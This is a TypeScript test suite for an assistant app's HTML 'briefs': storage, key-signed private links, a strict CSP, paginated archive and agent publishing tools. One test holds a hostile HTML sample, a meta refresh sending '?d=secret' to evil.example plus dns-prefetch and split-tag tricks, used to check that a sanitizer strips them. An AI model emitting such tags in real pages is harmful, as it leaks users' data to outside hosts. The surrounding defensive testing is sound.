import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { IncomingMessage, ServerResponse } from "node:http";
import { openDb } from "../src/db.js";
import { Pages } from "../src/pages.js";
import { Agent } from "../src/agent/agent.js";
import { TOOLS, toolByName } from "../src/tools/index.js";
import { ARCHIVE_PAGE_SIZE, BRIEF_CSP, briefsRoute, getBrief, listBriefs, saveBrief, stripActiveTags } from "../src/briefs.js";
import { zonedToUtc } from "../src/time.js";
import type { Config } from "../src/config.js";
import type { ToolCtx } from "../src/tools/types.js";

const TZ = "America/New_York";

function setup() {
  process.env.ANTHROPIC_API_KEY ??= "test-key";
  const home = mkdtempSync(join(tmpdir(), "mormo-briefs-"));
  const db = openDb(home);
  const cfg = {
    home, model: "claude-sonnet-5-5", advisor_model: "", timezone: TZ, effort: "medium", speed: "standard",
    session: { idle_hours: 6, max_messages: 400, rollover_tokens: 150_000 }, pages: { base_url: "https://mormo.example" },
  } as unknown as Config;
  // The real signer, so the key checks are the ones the server runs.
  const pages = new Pages(cfg, () => ({}), undefined, new Map());
  const ctx = { cfg, db, pages, mail: new Map(), calendars: new Map(), sendToOwner: async () => {}, now: () => Date.now() } as unknown as ToolCtx;
  const route = briefsRoute(db, pages, TZ);
  const get = async (url: string) => {
    const res = { status: 0, body: "", headers: {} as Record<string, string>, writeHead(s: number, h: Record<string, string>) { this.status = s; this.headers = h; return this; }, end(b: string) { this.body = b; return this; } };
    await route({} as IncomingMessage, res as unknown as ServerResponse, new URL(url, "https://mormo.example"), { "Content-Security-Policy": "default" });
    return res;
  };
  return { db, cfg, pages, ctx, get };
}

const DOC = (body: string) => `<!DOCTYPE html><html><head><meta charset="utf-8"><title>b</title><style>body{background:#f7f3ec}</style></head><body class="x">${body}</body></html>`;
const at = (d: number, h: number) => zonedToUtc(2026, 11, d, h, 0, TZ);

test("briefs: stored with kind, title and time, kept as written minus meta/link tags", () => {
  const { db } = setup();
  const id = saveBrief(db, { kind: "morning", title: "  Friday,\n dentist 3pm ", html: DOC("<h1>Hi</h1>") }, at(13, 7));
  const b = getBrief(db, id)!;
  assert.deepEqual({ ...b }, { id, kind: "morning", title: "Friday, dentist 3pm", created_at: at(13, 7), html: DOC("<h1>Hi</h1>") });
  assert.throws(() => db.prepare("INSERT INTO briefs(kind, title, created_at, html) VALUES('noon', 't', 1, 'x')").run(), /CHECK/);

  // Tags that act on open without a load CSP sees: gone, including split or nested tricks.
  const evil = `<meta http-equiv="refresh" content="0;url=https://evil.example/?d=secret"><LINK rel=dns-prefetch href=//x.evil.example><<link>meta http-equiv=refresh content=0><meta/HTTP-EQUIV=refresh content="0;url=x"><meta name="viewport" content="width=device-width"><p>ok</p>`;
  const clean = stripActiveTags(evil);
  assert.ok(!/http-equiv|<link/i.test(clean), clean);
  assert.ok(clean.endsWith(`<meta name="viewport" content="width=device-width"><p>ok</p>`), "viewport and content stay");
});

test("briefs: each link opens only its own brief, with its key; the archive needs its own", async () => {
  const { db, pages, get } = setup();
  const a = saveBrief(db, { kind: "morning", title: "A", html: DOC("<p>brief A</p>") }, at(12, 7));
  const b = saveBrief(db, { kind: "evening", title: "B", html: DOC("<p>brief B</p>") }, at(12, 19));
  const linkA = pages.signedLink(`/briefs/${a}`);
  const kA = new URL(linkA).searchParams.get("k")!;
  const kArchive = new URL(pages.signedLink("/briefs")).searchParams.get("k")!;

  const ok = await get(linkA);
  assert.equal(ok.status, 200);
  assert.ok(ok.body.includes("brief A"));
  assert.equal(ok.headers["Content-Security-Policy"], BRIEF_CSP);
  assert.match(BRIEF_CSP, /default-src 'none'/);
  assert.ok(!/script-src|https?:/.test(BRIEF_CSP), "no scripts, no external hosts");
  // The back link sits right after <body> and carries the archive's key, not this brief's.
  assert.ok(ok.body.includes(`<body class="x"><a href="${pages.signedLink("/briefs")}"`), ok.body.slice(0, 400));
  assert.ok(ok.body.includes("← all briefs"));

  assert.equal((await get(`/briefs/${b}?k=${kA}`)).status, 404, "A's key doesn't open B");
  assert.equal((await get(`/briefs/${a}`)).status, 404, "no key");
  assert.equal((await get(`/briefs/${a}?k=${kA.slice(0, -1)}x`)).status, 404, "wrong key");
  assert.equal((await get(`/briefs/999?k=${new URL(pages.signedLink("/briefs/999")).searchParams.get("k")}`)).status, 404, "signed but missing");
  assert.equal((await get(`/briefs?k=${kA}`)).status, 404, "a brief's key doesn't open the archive");
  assert.equal((await get(`/briefs/${a}?k=${kArchive}`)).status, 404, "the archive's key doesn't open a brief");
  assert.equal((await get(`/briefs?k=${kArchive}`)).status, 200);
  assert.equal((await get(`/briefsx?k=${kArchive}`)).status, 404);
});

test("briefs archive: newest first, grouped by local date, 50 to a page, newer/older links, kind filter", async () => {
  const { db, pages, get } = setup();
  // 60 briefs over 30 days: a morning and an evening each day, plus one 'other'.
  for (let d = 1; d <= 30; d++) {
    saveBrief(db, { kind: "morning", title: `Morning ${d}`, html: DOC("m") }, at(d, 7));
    saveBrief(db, { kind: "evening", title: `Evening ${d} <b>&</b>`, html: DOC("e") }, at(d, 19));
  }
  saveBrief(db, { kind: "other", title: "Trip digest", html: DOC("o") }, at(15, 12));
  const k = new URL(pages.signedLink("/briefs")).searchParams.get("k")!;

  const p1 = (await get(`/briefs?k=${k}`)).body;
  assert.ok(p1.includes("61 briefs"));
  const titles = (html: string) => [...html.matchAll(/<span class="title">([^<]*)<\/span>/g)].map((m) => m[1]);
  const first = titles(p1);
  assert.equal(first.length, ARCHIVE_PAGE_SIZE);
  assert.equal(first[0], "Evening 30 &#60;b&#62;&#38;&#60;/b&#62;", "newest first, escaped");
  assert.equal(first[1], "Morning 30");
  assert.ok(!p1.includes("<b>&</b>"));
  // Grouped under a heading per local day, newest day first; a day's briefs stay together.
  assert.ok(p1.indexOf("Monday, November 30, 2026") < p1.indexOf("Sunday, November 29, 2026"));
  assert.equal(p1.split("Monday, November 30, 2026").length, 2, "one heading per day");
  assert.ok(p1.includes('rel="next"') && !p1.includes('rel="prev"'));
  assert.ok(p1.includes(`href="?k=${k}&#38;page=2" rel="next"`));
  assert.ok(p1.includes("Page 1 of 2"));

  const p2 = (await get(`/briefs?k=${k}&page=2`)).body;
  const second = titles(p2);
  assert.equal(second.length, 11);
  assert.equal(second.at(-1), "Morning 1", "oldest last");
  assert.ok(p2.includes('rel="prev"') && !p2.includes('rel="next"'));
  assert.equal(new Set([...first, ...second]).size, 61, "no brief on both pages");
  // A page past the end shows the last one.
  assert.ok((await get(`/briefs?k=${k}&page=99`)).body.includes("Page 2 of 2"));

  const ev = (await get(`/briefs?k=${k}&kind=evening`)).body;
  assert.ok(ev.includes("30 briefs (evening)"));
  assert.ok(titles(ev).every((t) => t!.startsWith("Evening")));
  assert.ok(!ev.includes("rel=\"next\""), "30 fit on one page");
  assert.ok(ev.includes(`href="?k=${k}&#38;kind=evening" aria-current="page"`));
  const other = titles((await get(`/briefs?k=${k}&kind=other`)).body);
  assert.deepEqual(other, ["Trip digest"]);
  // An unknown kind is no filter.
  assert.ok((await get(`/briefs?k=${k}&kind=lunch`)).body.includes("61 briefs"));
  // Paging keeps the filter.
  for (let d = 1; d <= 25; d++) saveBrief(db, { kind: "evening", title: `Late ${d}`, html: DOC("e") }, at(d, 22));
  const ev1 = (await get(`/briefs?k=${k}&kind=evening`)).body;
  assert.ok(ev1.includes(`href="?k=${k}&#38;kind=evening&#38;page=2" rel="next"`));
  const ev2 = titles((await get(`/briefs?k=${k}&kind=evening&page=2`)).body);
  assert.equal(ev2.length, 5);
});

test("brief_publish from a standing-task run: no approval, a working private link, and brief_list finds it", async () => {
  const { db, ctx, get } = setup();
  const agent = new Agent(ctx, "test system", TOOLS);
  const results: string[] = [];
  const script = [
    { stop_reason: "tool_use", content: [{ type: "tool_use", id: "t1", name: "brief_publish", input: { kind: "evening", title: "Friday evening", html: DOC("<h1>Tonight</h1>") } }] },
    { stop_reason: "end_turn", content: [{ type: "text", text: "Here's tonight's brief." }] },
  ];
  (agent as unknown as { client: unknown }).client = {
    beta: {
      messages: {
        create: async (p: { messages: { content: unknown }[] }) => {
          results.push(JSON.stringify(p.messages.at(-1)!.content));
          const next = script.shift() ?? { stop_reason: "end_turn", content: [{ type: "text", text: "Done." }] };
          return { ...next, model: "test-model", usage: { input_tokens: 1, output_tokens: 1 } };
        },
      },
    },
  };
  const r = await agent.isolatedTurn("Write the evening brief and publish it.");
  assert.equal(r.notices.length, 0, "no approval asked");
  assert.equal(agent.actions.pending(Date.now()).length, 0);
  const url = /"url\\":\\"(https:[^"\\]+)/.exec(results[1]!)?.[1];
  assert.ok(url && url.startsWith("https://mormo.example/briefs/1?k="), results[1]);
  const page = await get(url);
  assert.equal(page.status, 200);
  assert.ok(page.body.includes("<h1>Tonight</h1>"));

  const listed = (await toolByName.get("brief_list")!.run({ days: 14, max: 30 }, ctx)) as { archive: string; total: number; untrusted_content: string };
  assert.equal(listed.total, 1);
  assert.ok(listed.untrusted_content.startsWith('<untrusted source="brief_list">'));
  const rows = JSON.parse(listed.untrusted_content.split("\n").slice(1, -1).join("\n")) as { id: number; kind: string; title: string; created_at: string; url: string }[];
  assert.deepEqual(rows.map((x) => [x.id, x.kind, x.title, x.url]), [[1, "evening", "Friday evening", url]]);
  assert.match(rows[0]!.created_at, /^\w{3} \d{4}-\d\d-\d\d \d\d:\d\d /);
  assert.ok((await get(listed.archive)).body.includes("Friday evening"));
  assert.equal(toolByName.get("brief_list")!.readsPrivateData, true);
  assert.ok(!toolByName.get("brief_publish")!.confirm && !toolByName.get("brief_publish")!.ownerOnly);
});

test("brief_list: days and kind narrow it, newest first", async () => {
  const { db, ctx } = setup();
  const now = Date.now();
  saveBrief(db, { kind: "morning", title: "old", html: "x" }, now - 20 * 86400_000);
  saveBrief(db, { kind: "morning", title: "tue", html: "x" }, now - 3 * 86400_000);
  saveBrief(db, { kind: "evening", title: "tue eve", html: "x" }, now - 3 * 86400_000 + 3600_000);
  const run = (i: object) => toolByName.get("brief_list")!.run(toolByName.get("brief_list")!.input.parse(i), ctx) as Promise<{ total: number; untrusted_content: string }>;
  const titles = async (i: object) => (JSON.parse((await run(i)).untrusted_content.split("\n").slice(1, -1).join("\n")) as { title: string }[]).map((x) => x.title);
  assert.deepEqual(await titles({}), ["tue eve", "tue"]);
  assert.deepEqual(await titles({ kind: "morning" }), ["tue"]);
  assert.deepEqual(await titles({ days: 30, kind: "morning" }), ["tue", "old"]);
  assert.deepEqual(await titles({ days: 30, max: 1 }), ["tue eve"]);
  assert.equal((await run({ days: 30, max: 1 })).total, 3);
  assert.equal(listBriefs(db).length, 3, "kept: nothing prunes briefs");
});
